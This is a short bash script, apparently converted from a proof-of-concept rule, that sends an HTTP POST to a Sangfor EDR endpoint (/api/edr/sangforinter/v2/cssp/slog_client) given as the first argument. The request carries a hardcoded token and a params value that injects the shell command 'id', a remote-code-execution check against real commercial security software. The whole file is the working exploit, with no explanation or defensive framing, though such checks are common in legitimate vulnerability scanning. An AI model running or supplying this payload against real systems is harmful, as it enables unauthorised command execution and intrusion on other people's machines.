#!/bin/bash
# Converted from pocs\sangfor-edr-cssp-rce.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/api/edr/sangforinter/v2/cssp/slog_client?token=eyJtZDUiOnRydWV9" "Content-Type:application/x-www-form-urlencoded" "{\"params\":\"w=123\\"'1234123'\\"|id\"}"
